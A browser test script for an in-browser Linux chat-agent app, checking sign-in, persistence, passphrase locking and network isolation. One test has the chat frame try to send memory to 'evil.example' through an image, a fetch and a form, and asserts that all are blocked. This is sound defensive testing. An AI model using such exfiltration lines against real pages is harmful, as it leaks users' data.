// PLAYWRIGHT=<playwright-core> CHROME=<chromium> node test_page.mjs [url] : the page in a real browser. Model replies are canned.
import assert from 'node:assert/strict'; import http from 'node:http'; import fs from 'node:fs'; import path from 'node:path'; import { createRequire } from 'node:module'; import { execFileSync } from 'node:child_process';
const { chromium } = createRequire(import.meta.url)(process.env.PLAYWRIGHT || 'playwright');
const root = path.resolve('site'), shots = process.env.SHOTS;
const types = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.wasm': 'application/wasm' };
const srv = http.createServer((q, a) => {
  const p = new URL(q.url, 'http://x').pathname;
  if (p === '/host.html') { a.writeHead(200, { 'content-type': 'text/html' }); return a.end('<body style="margin:0"><div id="b" style="height:100vh"></div>'); }
  const f = path.join(root, p.endsWith('/') ? p + 'index.html' : p);
  if (!f.startsWith(root) || !fs.existsSync(f)) { a.writeHead(404); return a.end(); }
  a.writeHead(200, { 'content-type': types[path.extname(f)] || 'application/octet-stream', 'content-length': fs.statSync(f).size, 'access-control-allow-origin': '*' }); fs.createReadStream(f).pipe(a);
});
await new Promise(r => srv.listen(0, r)); const PORT = srv.address().port, URL_ = process.argv[2] || `http://127.0.0.1:${PORT}/`, ALONE = URL_.startsWith('file:');
const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*, authorization', 'access-control-allow-methods': '*' };
const J = (r, o) => r.fulfill({ status: 200, headers: cors, contentType: 'application/json', body: JSON.stringify(o) });
async function world(ctx) {
  await ctx.route(/rapp-auth\..*\/device$/, r => J(r, { device_code: 'd', user_code: 'ABCD-1234', verification_uri: 'https://github.com/login/device', interval: 1, expires_in: 900 }));
  await ctx.route(/rapp-auth\..*\/poll$/, r => J(r, { access_token: 'ghu_REALtoken' }));
  await ctx.route(/api\.github\.com/, r => J(r, r.request().url().includes('/v2/token') ? { token: 'tid=REALsession', expires_at: Date.now() / 1000 + 1500, endpoints: { api: 'https://api.individual.githubcopilot.com' } } : { login: 'tester' }));
  await ctx.route(/githubcopilot\.com/, r => {
    if (r.request().method() === 'OPTIONS') return r.fulfill({ status: 200, headers: cors });
    if (r.request().url().endsWith('/models')) return J(r, { data: [{ id: 'gpt-4o', name: 'GPT-4o', capabilities: { type: 'chat', supports: { tool_calls: true } }, model_picker_enabled: true }] });
    const b = JSON.parse(r.request().postData()), last = b.messages.at(-1), used = last.role === 'tool';
    const call = { id: 'c1', type: 'function', function: { name: 'ManageMemory', arguments: '{"memory_type":"fact","content":"The lantern is in the attic","importance":3}' } };
    const say = used ? 'Remembered. The lantern is in the attic.' : null, plain = !/remember/i.test(String(last.content));
    const text = say || (plain ? 'Hello from inside Linux.' : null);
    if (!b.stream) return J(r, { choices: [{ index: 0, message: text ? { role: 'assistant', content: text } : { role: 'assistant', content: null, tool_calls: [call] }, finish_reason: text ? 'stop' : 'tool_calls' }] });
    const ev = o => 'data: ' + JSON.stringify(o) + '\n\n';
    r.fulfill({ status: 200, headers: cors, contentType: 'text/event-stream', body: ev({ choices: [{ index: 0, delta: text ? { content: text } : { tool_calls: [{ index: 0, ...call }] } }] }) + ev({ choices: [{ index: 0, delta: {}, finish_reason: text ? 'stop' : 'tool_calls' }] }) + 'data: [DONE]\n\n' });
  });
}
const br = await chromium.launch({ executablePath: process.env.CHROME });
const ctx = await br.newContext({ viewport: { width: 1180, height: 760 } }); await world(ctx);
const watch = p => { p.bad = []; p.on('pageerror', e => p.bad.push(e.message)); p.on('console', c => c.type() === 'error' && p.bad.push(c.text())); return p; };
const shot = (p, n) => shots && p.screenshot({ path: `${shots}/${n}.png` });
const up = p => p.waitForFunction(() => document.documentElement.dataset.ready, null, { timeout: 90000 });
const test = async (n, fn) => { const t = Date.now(); try { const r = await fn(); console.log(`ok   ${n} (${((Date.now() - t) / 1000).toFixed(1)}s) ${r || ''}`); } catch (e) { process.exitCode = 1; console.log(`FAIL ${n}\n${e.stack.split('\n').slice(0, 8).join('\n')}`); } };
const say = async (f, text) => { const box = f.locator('textarea, input[type=text]').filter({ visible: true }).last(); await box.fill(text); await box.press('Enter'); };
const page = watch(await ctx.newPage()), chat = page.frameLocator('#chat');
const asked = []; page.on('request', q => /^(https?|wss?):/.test(q.url()) && asked.push(q.url()));
await test('opens', async () => { await page.goto(URL_); await up(page); await chat.locator('header').first().waitFor(); await page.waitForTimeout(1500); await shot(page, '1-open'); if (ALONE) assert.deepEqual(asked, [], 'a file on its own should ask the network for nothing'); });
await test('the chat page cannot see this browser’s storage for the site', async () => {
  const f = page.frames().find(x => x.parentFrame() === page.mainFrame()); await page.evaluate(() => localStorage.setItem('vb_gh_token', 'fake'));
  assert.equal(await f.evaluate(() => { try { return parent.localStorage.getItem('vb_gh_token'); } catch (e) { return 'blocked'; } }), 'blocked'); assert.equal(await f.evaluate(() => localStorage.getItem('vb_gh_token')), null); });
await test('signs in from the page', async () => {
  const f = page.frames().find(x => x.parentFrame() === page.mainFrame());
  await chat.getByRole('button', { name: 'Sign in with GitHub' }).click(); await chat.getByText('ABCD-1234').first().waitFor();
  for (let i = 0; ; i++) { const s = await f.evaluate(() => fetch('/health').then(r => r.json())); if (!/unauth/.test(s.status)) break; if (i > 20) throw new Error(JSON.stringify(s)); await page.waitForTimeout(500); } });
await test('chats in the real page and runs an agent', async () => { await say(chat, 'Please remember where the lantern is'); await chat.getByText('Remembered. The lantern is in the attic.').first().waitFor({ timeout: 30000 }); await page.waitForTimeout(600); await shot(page, '2-chat'); });
await test('a real terminal', async () => { await page.click('#b-term'); await page.waitForTimeout(1200); await page.keyboard.type('uname -srm; cat ~/.brainstem/COMMIT; echo "typed here" > ~/note.txt\n'); await page.waitForTimeout(1500); await shot(page, '3-terminal'); assert.match(await page.locator('#terminal').innerText(), /Linux 7/); await page.click('#b-term'); });
await test('memory, files and sign-in survive a reload', async () => {
  await page.waitForTimeout(1500); await page.evaluate(() => brainstem.save()); const t = Date.now(); await page.reload(); await up(page); const ms = Date.now() - t;
  const f = page.frames().find(x => x.parentFrame() === page.mainFrame()); const s = await f.evaluate(() => fetch('/health').then(r => r.json())); assert.doesNotMatch(s.status, /unauth/);
  await page.click('#b-term'); await page.waitForTimeout(1000); await page.keyboard.type('cat ~/note.txt; cat ~/.brainstem/src/rapp_brainstem/.brainstem_data/*/*.json ~/.brainstem/src/rapp_brainstem/.brainstem_data/*.json 2>/dev/null | grep -o "The lantern is in the attic"\n'); await page.waitForTimeout(1500);
  const text = await page.locator('#terminal').innerText(); assert.match(text, /typed here\s*\n/); assert.match(text, /\n\s*The lantern is in the attic/); return `back in ${(ms / 1000).toFixed(1)}s`; });
await test('a second tab does not overwrite the first', async () => { const p = await ctx.newPage(); await p.goto(URL_); await up(p); assert.match(await p.textContent('#note'), /another tab/); await p.close(); });
if (!ALONE) await test('works inside another site, after being allowed', async () => {
  const p = watch(await ctx.newPage()); await p.goto(`http://localhost:${PORT}/host.html`);
  await p.evaluate(async u => { const { brainstem } = await import(u + 'embed.js'); window.b = await brainstem(document.getElementById('b')); }, URL_);
  const inner = p.frameLocator('#b iframe'); const chatIn = p.frames().find(f => f.url().startsWith(URL_)).childFrames()[0];
  await chatIn.evaluate(() => fetch('/login', { method: 'POST' })); await p.waitForTimeout(3500);
  const no = p.evaluate(() => b.ask('hi').catch(e => e.message)); await inner.getByRole('button', { name: 'Don’t allow' }).click(); assert.equal(await no, 'not allowed');
  const yes = p.evaluate(() => b.ask('hi')); await inner.getByRole('button', { name: 'Allow', exact: true }).click(); assert.equal(await yes, 'Hello from inside Linux.'); await shot(p, '4-embedded'); await p.close(); });
const frame = p => p.frames().find(x => x.parentFrame() === p.mainFrame());
const fresh = async (config, prep) => { const c = await br.newContext({ viewport: { width: 1180, height: 760 }, acceptDownloads: true }); await world(c); if (config) await c.route(/\/config\.json$/, r => J(r, config)); await prep?.(c); const p = watch(await c.newPage()); await p.goto(URL_); return p; };
const signIn = async p => { await frame(p).evaluate(() => fetch('/login', { method: 'POST' })); for (let i = 0; i < 20; i++) { const s = await frame(p).evaluate(() => fetch('/login/poll', { method: 'POST' }).then(r => r.json())); if (s.status === 'ok') return; await p.waitForTimeout(600); } throw new Error('never signed in'); };
const signedIn = p => frame(p).evaluate(() => fetch('/chat', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"user_input":"hi"}' }).then(r => r.json()).then(d => d.response || ''));
const kept = p => p.evaluate(async () => { const d = await new Promise(ok => { const r = indexedDB.open('brainstem-tab'); r.onsuccess = () => ok(r.result); }), t = d.transaction('kv').objectStore('kv'), get = q => new Promise(ok => { q.onsuccess = () => ok(q.result); });
  const keys = await get(t.getAllKeys()), vals = await get(d.transaction('kv').objectStore('kv').getAll()); let all = '';
  for (const v of vals) for (const x of [v, v?.bytes, v?.sealed]) if (x instanceof Uint8Array) { all += new TextDecoder('latin1').decode(x); if (x[0] === 0x1f && x[1] === 0x8b) all += await new Response(new Blob([x]).stream().pipeThrough(new DecompressionStream('gzip'))).text(); } else all += JSON.stringify(x, (k, y) => y instanceof Uint8Array ? 0 : y) || '';
  return { keys, all, session: Object.values(sessionStorage).join(), sealed: vals.filter(v => v.sealed).length }; });
const unlockWith = async (p, w) => { await p.locator('#secret input').first().fill(w); await p.locator('#secret button.main').click(); };

await test('“Get help” shows the text first and never touches this computer', async () => {
  const mine = []; page.on('request', q => /:7071/.test(q.url()) && mine.push(q.url())); let opened = 0; ctx.on('page', () => opened++);
  await frame(page).evaluate(() => { fullTranscript.push({ role: 'user', content: 'my key is ghp_' + 'a'.repeat(36) }); shareWithAdmin(); });
  await page.locator('#help textarea').waitFor(); const t = await page.locator('#help textarea').inputValue(); assert.ok(t.length > 100); assert.doesNotMatch(t, /ghp_a/); assert.equal(opened, 0); await shot(page, '6-help');
  await page.fill('#help textarea', 'only this'); await ctx.route(/github\.com\/.*issues/, r => r.fulfill({ body: 'x' })); const [tab] = await Promise.all([ctx.waitForEvent('page'), page.click('#help button.main')]); await tab.waitForURL(/github/); assert.equal(new URL(tab.url()).searchParams.get('body'), 'only this'); await tab.close(); assert.deepEqual(mine, []); });
await test('the chat page cannot send anything to other sites', async () => {
  let out = 0; await ctx.route(/evil\.example/, r => { out++; r.fulfill({ body: 'x' }); });
  await frame(page).evaluate(async () => { document.body.append(Object.assign(new Image(), { src: 'https://evil.example/i?memory' })); await fetch('https://evil.example/f').catch(() => {}); const f = document.createElement('form'); f.action = 'https://evil.example/s'; document.body.append(f); f.submit(); await new Promise(r => setTimeout(r, 500)); }); assert.equal(out, 0); page.bad = page.bad.filter(b => !/evil\.example/.test(b)); });
await test('nothing stored holds a real token; closing the tab signs you out', async () => {
  await page.evaluate(() => brainstem.save()); const k = await kept(page); assert.ok(k.keys.includes('files') && !k.keys.includes('vault')); assert.match(k.all, /lantern is in the attic/); assert.doesNotMatch(k.all, /REAL/);
  await page.close(); const p = watch(await ctx.newPage()); await p.goto(URL_); await up(p); assert.match((await frame(p).evaluate(() => fetch('/health').then(r => r.json()))).status, /unauth/); await p.close(); });
await test('a new site is asked about, and the answer is kept', async () => {
  const p = await fresh(null, c => c.route(/new\.example/, r => r.fulfill({ headers: cors, body: 'fetched it' }))); await up(p); await p.click('#b-term'); await p.waitForFunction(() => document.activeElement?.className.includes('xterm')); await p.waitForTimeout(800);
  const run = 'python3 -c "import urllib.request as u; print(u.urlopen(\'https://new.example/\').read())"\n'; await p.keyboard.type(run); await p.getByText('wants to contact new.example').waitFor({ timeout: 60000 }); await shot(p, '7-site'); await p.getByRole('button', { name: 'Block' }).click(); await p.waitForTimeout(1500); assert.match(await p.locator('#terminal').innerText(), /403/);
  await p.evaluate(() => 0); await p.waitForTimeout(60000); await p.click('#terminal'); await p.keyboard.type(run); await p.getByRole('button', { name: 'Always allow' }).click({ timeout: 20000 }); await p.waitForTimeout(1500); assert.match(await p.locator('#terminal').innerText(), /fetched it/); assert.match((await kept(p)).all, /new\.example/); await p.context().close(); });
let locked;
await test('a lock seals everything stored, and keeps you signed in', async () => {
  const p = await fresh(); await up(p); await signIn(p); assert.match(await signedIn(p), /Hello/); await frame(p).evaluate(() => fetch('/chat', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"user_input":"Please remember it"}' })); await p.evaluate(() => brainstem.save());
  await p.click('#b-lock'); await unlockWith(p, 'short'); assert.match(await p.locator('#secret b').textContent(), /12/); const [a, b] = await p.locator('#secret input').all(); await a.fill('correct horse battery'); await b.fill('correct horse battery'); await shot(p, '8-lock'); await p.locator('#secret button.main').click(); await p.getByText('Locked with your passphrase').waitFor();
  const k = await kept(p); assert.doesNotMatch(k.all, /lantern|REAL|_tab_/); assert.equal(k.session, ''); assert.equal(k.sealed, k.keys.length - 1); 
  await p.click('#b-keep'); const [d] = await Promise.all([p.waitForEvent('download'), p.getByRole('button', { name: 'Save the file' }).click()]); locked = await d.path(); assert.doesNotMatch(fs.readFileSync(locked, 'latin1'), /lantern|REAL|_tab_/); locked = { name: 'my.brainstem', mimeType: 'application/octet-stream', buffer: fs.readFileSync(locked) };
  await p.click('#b-lock'); await p.locator('#secret input').first().waitFor(); await unlockWith(p, 'not the passphrase'); await p.getByText('That isn’t it').waitFor(); await unlockWith(p, 'correct horse battery'); await up(p); assert.match(await signedIn(p), /Hello/); assert.doesNotMatch((await kept(p)).all, /lantern|REAL|_tab_/);
  await p.click('#b-unlock'); await p.getByRole('button', { name: 'Take it off' }).click(); await p.getByText('The passphrase is off').waitFor(); const o = await kept(p); assert.ok(!o.keys.includes('lock') && !o.keys.includes('vault')); assert.doesNotMatch(o.all, /REAL/); assert.match(o.all, /lantern/); await p.context().close(); });
await test('a locked copy opens in another browser with its passphrase only', async () => {
  const p = await fresh(); await up(p); await p.setInputFiles('#file', locked); await unlockWith(p, 'wrong one entirely'); await p.getByText('That isn’t it').waitFor(); await unlockWith(p, 'correct horse battery'); await p.getByRole('button', { name: 'Replace' }).click(); await p.locator('#secret input').first().waitFor(); await p.waitForTimeout(500); await p.waitForFunction(() => document.getElementById('secret').open); await unlockWith(p, 'correct horse battery'); await up(p); assert.match(await signedIn(p), /Hello/); await p.context().close(); });
await test('someone who used the older version keeps everything, and their token leaves storage', async () => {
  const old = execFileSync('python3', ['-c', `import tarfile,io,json,sys
b=io.BytesIO();t=tarfile.open(fileobj=b,mode='w:gz')
for n,d in (('gone.json','[]'),('root/.brainstem/src/rapp_brainstem/.copilot_token',json.dumps({'access_token':'ghu_REALtoken','refresh_token':None,'saved_at':1})),('root/note.txt','my old note')):
  i=tarfile.TarInfo(n);i.size=len(d);t.addfile(i,io.BytesIO(d.encode()))
t.close();sys.stdout.write(b.getvalue().hex())`], { encoding: 'utf8' });
  const p = await fresh(); await up(p); await p.evaluate(async h => { const d = await new Promise(ok => { const r = indexedDB.open('brainstem-tab'); r.onsuccess = () => ok(r.result); }), t = d.transaction('kv', 'readwrite'); t.objectStore('kv').put({ bytes: Uint8Array.from(h.match(/../g), x => parseInt(x, 16)), at: 1 }, 'files'); await new Promise(ok => { t.oncomplete = ok; }); }, old);
  assert.match((await kept(p)).all, /REAL/); await p.reload(); await up(p); await p.waitForTimeout(1500); const k = await kept(p); assert.doesNotMatch(k.all, /REAL/); assert.match(k.all, /my old note/); assert.match(await signedIn(p), /Hello/); await p.context().close(); });
if (!ALONE) await test('company settings: a passphrase is required and only listed sites work', async () => {
  const p = await fresh({ relay: '', requirePassphrase: true, askAboutOtherSites: false, sites: ['ok.example'] }, c => c.route(/ok\.example/, r => r.fulfill({ headers: cors, body: 'listed' }))); await p.locator('#secret input').first().waitFor({ timeout: 60000 }); await p.keyboard.press('Escape'); await p.keyboard.press('Escape'); await p.waitForTimeout(300); assert.ok(await p.evaluate(() => document.getElementById('secret').open)); const [a, b] = await p.locator('#secret input').all(); await a.fill('a company passphrase'); await b.fill('a company passphrase'); await p.locator('#secret button.main').click(); await up(p); assert.ok(await p.locator('#b-unlock').isHidden());
  await p.click('#b-term'); await p.waitForFunction(() => document.activeElement?.className.includes('xterm')); await p.waitForTimeout(800); await p.keyboard.type('for s in ok no; do python3 -c "import requests; r=requests.get(\'https://$s.example/\'); print(r.status_code, r.text)"; done\n'); await p.locator('#terminal').getByText('403 no.example is not').waitFor({ timeout: 40000 }); const t = await p.locator('#terminal').innerText(); assert.match(t, /200 listed/); assert.match(t, /403 no\.example is not on your/); await p.context().close(); });
if (!ALONE) await test('a damaged or swapped machine is not started', async () => {
  const p = await fresh(null, c => c.route(/state\.bin\.zst/, async r => { const b = Buffer.from(fs.readFileSync('site/state.bin.zst')); b[5000] ^= 1; await r.fulfill({ body: b }); })); await p.getByText('arrived damaged').waitFor({ timeout: 30000 }); await p.context().close(); });
await test('fits a phone', async () => { const c = await br.newContext({ viewport: { width: 390, height: 780 }, isMobile: true, hasTouch: true, deviceScaleFactor: 2 }); await world(c); const p = await c.newPage(); await p.goto(URL_); await up(p); await p.waitForTimeout(1200); await shot(p, '5-phone'); assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth)); await c.close(); });
console.log('page errors:', page.bad.length ? page.bad : 'none');
await br.close(); process.exit();
